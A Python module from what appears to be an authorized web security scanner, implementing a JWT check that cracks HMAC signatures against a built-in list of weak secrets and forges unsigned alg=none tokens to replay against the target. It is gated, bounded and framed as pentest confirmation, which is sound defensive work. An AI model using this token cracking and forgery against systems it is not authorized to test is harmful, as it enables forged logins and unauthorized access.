"""JWT security confirmation check (active companion to jwt_analysis).

jwt_analysis (recon) finds and decodes JWTs without using them. This check
actively proves exploitability:

1. WEAK HMAC SECRET (offline): for HS256/384/512 tokens, try to reproduce the
   signature locally with a small embedded list of well-known weak secrets.
   A local signature match is cryptographic proof — no server contact needed.
   Evidence stores only the secret's sha256 and length, never the secret.

2. ALG=NONE ACCEPTANCE (online, bounded): forge an unsigned (alg=none) copy of
   the found token and replay it to the SAME endpoint in the SAME position
   (Authorization header or cookie). Confirmation requires the forged request
   to receive the same success-class response as the real token. A 401/403
   rejection is recorded as honest rejection.

SAFETY & OPERATIONAL GUARANTEES:
- Disabled by default; requires checks.jwt_security.enabled +
  authorization.acknowledged.
- Never modifies token claims beyond the alg change; never escalates roles,
  user ids, or expiry. The forged token is bit-identical except for the
  header algorithm and (empty) signature.
- At most 2 extra requests per token (forged replay + optional control).
- Token payloads are NEVER stored in evidence — only algorithm and source.
"""

import base64
import hashlib
import hmac
import json
import re
import uuid

from challenger.checks.base import Check, CheckContext, CheckResult, make_error_finding
from challenger.checks.injection_common import get_baseline_response, injection_gates
from challenger.models import Confidence, Finding, FindingStatus, Observation, Severity

_JWT_RE = re.compile(rb"eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*")

# Small embedded list of notorious weak JWT HMAC secrets. Deliberately short:
# this is proof-of-weakness, not a cracking rig.
_WEAK_SECRETS: tuple[str, ...] = (
    "secret", "password", "changeme", "jwt-secret", "jwt_secret",
    "your-256-bit-secret", "your_jwt_secret", "supersecret", "secret123",
    "1234567890", "qwerty", "letmein", "admin", "test", "development",
    "mysecret", "my-secret", "my_secret", "signingkey", "signing-secret",
    "hmac-secret", "shhhhh", "s3cr3t", "keyboard cat", "default",
)

_HMAC_HASHES = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}


def _b64url_decode(seg: str) -> bytes:
    pad = "=" * (-len(seg) % 4)
    return base64.urlsafe_b64decode(seg + pad)


def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def _crack_hmac(signing_input: bytes, signature: bytes, alg: str) -> str | None:
    """Return the weak secret if it reproduces the signature, else None."""
    hashfn = _HMAC_HASHES.get(alg)
    if hashfn is None:
        return None
    for secret in _WEAK_SECRETS:
        digest = hmac.new(secret.encode(), signing_input, hashfn).digest()
        if hmac.compare_digest(digest, signature):
            return secret
    return None


def _find_tokens(resp) -> list[dict]:
    """Locate JWTs in Authorization header, Set-Cookie values, and body.

    Returns list of dicts: {token, source, location} where location carries
    what's needed to replay ("authorization" or ("cookie", name))."""
    found: list[dict] = []
    seen: set[str] = set()

    for name, value in resp.headers:
        lname = name.lower()
        if lname == "authorization" and value.lower().startswith("bearer "):
            tok = value[7:].strip()
            if _JWT_RE.match(tok.encode()) and tok not in seen:
                seen.add(tok)
                found.append({"token": tok, "source": "authorization_header", "location": "authorization"})
        elif lname == "set-cookie":
            first = value.split(";", 1)[0]
            if "=" in first:
                cname, cval = first.split("=", 1)
                if _JWT_RE.match(cval.strip().encode()) and cval.strip() not in seen:
                    seen.add(cval.strip())
                    found.append({"token": cval.strip(), "source": f"cookie:{cname.strip()}", "location": ("cookie", cname.strip())})

    for m in _JWT_RE.finditer(resp.body or b""):
        tok = m.group(0).decode()
        if tok not in seen:
            seen.add(tok)
            found.append({"token": tok, "source": "body", "location": "body"})

    return found


def _find_session_tokens(ctx: CheckContext) -> list[dict]:
    """Pull real JWTs captured from a completed login session for ctx.target.origin."""
    registry = getattr(ctx, "sessions", None)
    if registry is None or not hasattr(registry, "session_for"):
        return []
    session = registry.session_for(ctx.target.origin)
    if session is None or not getattr(session, "success", False):
        return []

    found: list[dict] = []
    seen: set[str] = set()
    captured = getattr(session, "captured_token", None) or ""
    if captured and _JWT_RE.match(captured.encode()):
        seen.add(captured)
        auth_headers = getattr(session, "auth_headers", None) or {}
        hdr_name = next(iter(auth_headers.keys()), "Authorization")
        src_label = getattr(session, "token_source", None) or "login"
        found.append(
            {
                "token": captured,
                "source": f"login:{src_label}",
                "location": ("authorization_header", hdr_name, auth_headers.get(hdr_name, "")),
            }
        )

    cookie_hdr = getattr(session, "cookie_header", "") or ""
    for seg in cookie_hdr.split(";"):
        part = seg.strip()
        if "=" not in part:
            continue
        cname, cval = part.split("=", 1)
        cname, cval = cname.strip(), cval.strip()
        if cname and _JWT_RE.match(cval.encode()) and cval not in seen:
            seen.add(cval)
            found.append(
                {
                    "token": cval,
                    "source": f"login_cookie:{cname}",
                    "location": ("cookie", cname),
                }
            )
    return found


class JWTSecurityCheck(Check):
    """JWT exploitability confirmation check.

    Kill-chain phase: exploitation_confirmation — a cracked signing secret or
    an accepted unsigned token is proof the token scheme is forgeable.
    """

    name: str = "jwt_security"
    required: bool = False

    def run(self, ctx: CheckContext) -> CheckResult:
        cfg = getattr(ctx.config.checks, "jwt_security", None)
        gated = injection_gates(ctx, self.name, cfg)
        if gated is not None:
            return gated

        baseline, err = get_baseline_response(ctx, self.name)
        if err is not None:
            return err

        tokens: list[dict] = []
        seen_digests: set[str] = set()
        for entry in (*_find_session_tokens(ctx), *_find_tokens(baseline)):
            dig = hashlib.sha256(entry["token"].encode("utf-8", errors="replace")).hexdigest()
            if dig not in seen_digests:
                seen_digests.add(dig)
                tokens.append(entry)
        if not tokens:
            return CheckResult()

        observations: list[Observation] = []
        findings: list[Finding] = []

        for entry in tokens[:3]:  # bounded: at most 3 tokens per target
            token = entry["token"]
            try:
                header_seg, payload_seg, sig_seg = token.split(".")
                header = json.loads(_b64url_decode(header_seg))
            except Exception:
                continue

            alg = str(header.get("alg", ""))
            tok_id = uuid.uuid4().hex[:6]
            obs_id = f"{ctx.run_id}-obs-jwtsec-{tok_id}"
            stable_key = f"jwt_security_{entry['source']}"

            # --- Test 1: offline weak-secret crack -------------------------
            if alg in _HMAC_HASHES and sig_seg:
                try:
                    signature = _b64url_decode(sig_seg)
                except Exception:
                    signature = b""
                signing_input = f"{header_seg}.{payload_seg}".encode()
                cracked = _crack_hmac(signing_input, signature, alg) if signature else None

                if cracked is not None:
                    obs = Observation(
                        id=obs_id + "-crack",
                        run_id=ctx.run_id,
                        check=self.name,
                        kind="jwt_weak_secret_cracked",
                        evidence={
                            "algorithm": alg,
                            "token_source": entry["source"],
                            "secret_sha256": hashlib.sha256(cracked.encode()).hexdigest(),
                            "secret_length": len(cracked),
                        },
                        timestamp=ctx.current_iso_timestamp,
                    )
                    observations.append(obs)
                    findings.append(
                        Finding(
                            id=f"{ctx.run_id}-find-jwtsec-crack-{tok_id}",
                            run_id=ctx.run_id,
                            check=self.name,
                            status=FindingStatus.confirmed,
                            severity=Severity.high,
                            confidence=Confidence.high,
                            rationale=(
                                f"JWT ({alg}) from {entry['source']} is signed with a well-known weak "
                                "secret: the signature was reproduced offline using the embedded wordlist. "
                                "Any attacker can now mint valid tokens. The secret itself is not stored "
                                "(sha256 + length only). (CWE-326)"
                            ),
                            verification_predicate="signature_reproduced_offline == True",
                            observation_ids=[obs.id],
                            reason_code="jwt_weak_secret_cracked",
                            timestamp=ctx.current_iso_timestamp,
                            rule_id="jwt_weak_secret_cracked",
                            target_origin=ctx.target.origin,
                            stable_key=stable_key,
                        )
                    )

            # --- Test 2: alg=none replay (only for replayable locations) ---
            loc = entry["location"]
            if loc in ("authorization",) or (
                isinstance(loc, tuple) and loc[0] in ("cookie", "authorization_header")
            ):
                none_header = _b64url_encode(json.dumps({"alg": "none", "typ": "JWT"}).encode())
                forged = f"{none_header}.{payload_seg}."

                if loc == "authorization":
                    orig_headers = [("Authorization", f"Bearer {token}")]
                    replay_headers = [("Authorization", f"Bearer {forged}")]
                elif isinstance(loc, tuple) and loc[0] == "authorization_header":
                    hdr_name = loc[1]
                    orig_val = loc[2] or f"Bearer {token}"
                    prefix = orig_val[: len(orig_val) - len(token)] if orig_val.endswith(token) else "Bearer "
                    orig_headers = [(hdr_name, f"{prefix}{token}")]
                    replay_headers = [(hdr_name, f"{prefix}{forged}")]
                else:
                    cname = loc[1]
                    orig_headers = [("Cookie", f"{cname}={token}")]
                    replay_headers = [("Cookie", f"{cname}={forged}")]

                try:
                    anon_resp = ctx.unauthenticated_request("GET", ctx.target, headers=[])
                    orig_resp = ctx.unauthenticated_request("GET", ctx.target, headers=orig_headers)
                except Exception as exc:
                    findings.append(
                        make_error_finding(
                            ctx,
                            check_name=self.name,
                            reason_code="probe_request_failed",
                            message=f"alg=none auth control check failed: {exc}",
                        )
                    )
                    continue

                anon_rejected = anon_resp.status_code in (401, 403)
                orig_accepted = 200 <= orig_resp.status_code < 300
                if not (anon_rejected and orig_accepted):
                    obs = Observation(
                        id=obs_id + "-none",
                        run_id=ctx.run_id,
                        check=self.name,
                        kind="jwt_none_alg_replay",
                        evidence={
                            "token_source": entry["source"],
                            "anon_status": anon_resp.status_code,
                            "original_token_status": orig_resp.status_code,
                            "forged_status": None,
                            "auth_enforced": False,
                        },
                        timestamp=ctx.current_iso_timestamp,
                    )
                    observations.append(obs)
                    findings.append(
                        Finding(
                            id=f"{ctx.run_id}-find-jwtsec-none-{tok_id}",
                            run_id=ctx.run_id,
                            check=self.name,
                            status=FindingStatus.inconclusive,
                            severity=None,
                            confidence=Confidence.low,
                            rationale=(
                                f"Cannot prove alg=none acceptance on this endpoint: anonymous "
                                f"request returned HTTP {anon_resp.status_code} (expected 401/403) "
                                f"and original token returned HTTP {orig_resp.status_code}."
                            ),
                            verification_predicate="anon_rejected_401_403 AND original_token_accepted",
                            observation_ids=[obs.id],
                            reason_code="none_alg_unauthenticated_endpoint",
                            timestamp=ctx.current_iso_timestamp,
                            rule_id="jwt_none_alg_accepted",
                            target_origin=ctx.target.origin,
                            stable_key=stable_key,
                        )
                    )
                    continue

                try:
                    replay_resp = ctx.unauthenticated_request("GET", ctx.target, headers=replay_headers)
                except Exception as exc:
                    findings.append(
                        make_error_finding(
                            ctx,
                            check_name=self.name,
                            reason_code="probe_request_failed",
                            message=f"alg=none replay failed: {exc}",
                        )
                    )
                    continue

                soft404 = ctx.get_soft404_baseline()
                is_soft404 = soft404.available and soft404.matches_response(
                    replay_resp.status_code,
                    replay_resp.body or b"",
                    probed_path=ctx.target.path or "/",
                )
                same_success = (
                    not is_soft404
                    and replay_resp.status_code == orig_resp.status_code
                    and 200 <= orig_resp.status_code < 300
                    and abs(len(replay_resp.body or b"") - len(orig_resp.body or b""))
                    <= max(100, int(len(orig_resp.body or b"") * 0.1))
                )

                obs = Observation(
                    id=obs_id + "-none",
                    run_id=ctx.run_id,
                    check=self.name,
                    kind="jwt_none_alg_replay",
                    evidence={
                        "token_source": entry["source"],
                        "anon_status": anon_resp.status_code,
                        "original_token_status": orig_resp.status_code,
                        "forged_status": replay_resp.status_code,
                        "auth_enforced": True,
                    },
                    timestamp=ctx.current_iso_timestamp,
                )
                observations.append(obs)

                if replay_resp.status_code in (401, 403):
                    findings.append(
                        Finding(
                            id=f"{ctx.run_id}-find-jwtsec-none-{tok_id}",
                            run_id=ctx.run_id,
                            check=self.name,
                            status=FindingStatus.rejected,
                            severity=None,
                            confidence=Confidence.high,
                            rationale=(
                                f"Unsigned (alg=none) JWT replay to the same endpoint was rejected with "
                                f"HTTP {replay_resp.status_code}; the server verifies signatures."
                            ),
                            verification_predicate="unsigned_token_accepted == False",
                            observation_ids=[obs.id],
                            reason_code="none_alg_rejected",
                            timestamp=ctx.current_iso_timestamp,
                            rule_id="jwt_none_alg_accepted",
                            target_origin=ctx.target.origin,
                            stable_key=stable_key,
                        )
                    )
                elif same_success:
                    findings.append(
                        Finding(
                            id=f"{ctx.run_id}-find-jwtsec-none-{tok_id}",
                            run_id=ctx.run_id,
                            check=self.name,
                            status=FindingStatus.confirmed,
                            severity=Severity.critical,
                            confidence=Confidence.high,
                            rationale=(
                                f"Endpoint rejected anonymous requests (HTTP {anon_resp.status_code}) "
                                f"and accepted the genuine token (HTTP {orig_resp.status_code}), yet "
                                f"unsigned (alg=none) JWT replay also received HTTP "
                                f"{replay_resp.status_code}: the server accepts unsigned tokens. "
                                "Claims were not modified. (CWE-347)"
                            ),
                            verification_predicate="anon_rejected_401_403 AND original_token_accepted AND unsigned_token_accepted",
                            observation_ids=[obs.id],
                            reason_code="none_alg_accepted",
                            timestamp=ctx.current_iso_timestamp,
                            rule_id="jwt_none_alg_accepted",
                            target_origin=ctx.target.origin,
                            stable_key=stable_key,
                        )
                    )
                else:
                    findings.append(
                        Finding(
                            id=f"{ctx.run_id}-find-jwtsec-none-{tok_id}",
                            run_id=ctx.run_id,
                            check=self.name,
                            status=FindingStatus.inconclusive,
                            severity=None,
                            confidence=Confidence.low,
                            rationale=(
                                f"alg=none replay returned HTTP {replay_resp.status_code} vs original "
                                f"{orig_resp.status_code}; outcome is ambiguous."
                            ),
                            verification_predicate="unsigned_token_accepted == UNKNOWN",
                            observation_ids=[obs.id],
                            reason_code="none_alg_ambiguous",
                            timestamp=ctx.current_iso_timestamp,
                            rule_id="jwt_none_alg_accepted",
                            target_origin=ctx.target.origin,
                            stable_key=stable_key,
                        )
                    )

        return CheckResult(observations=observations, findings=findings)
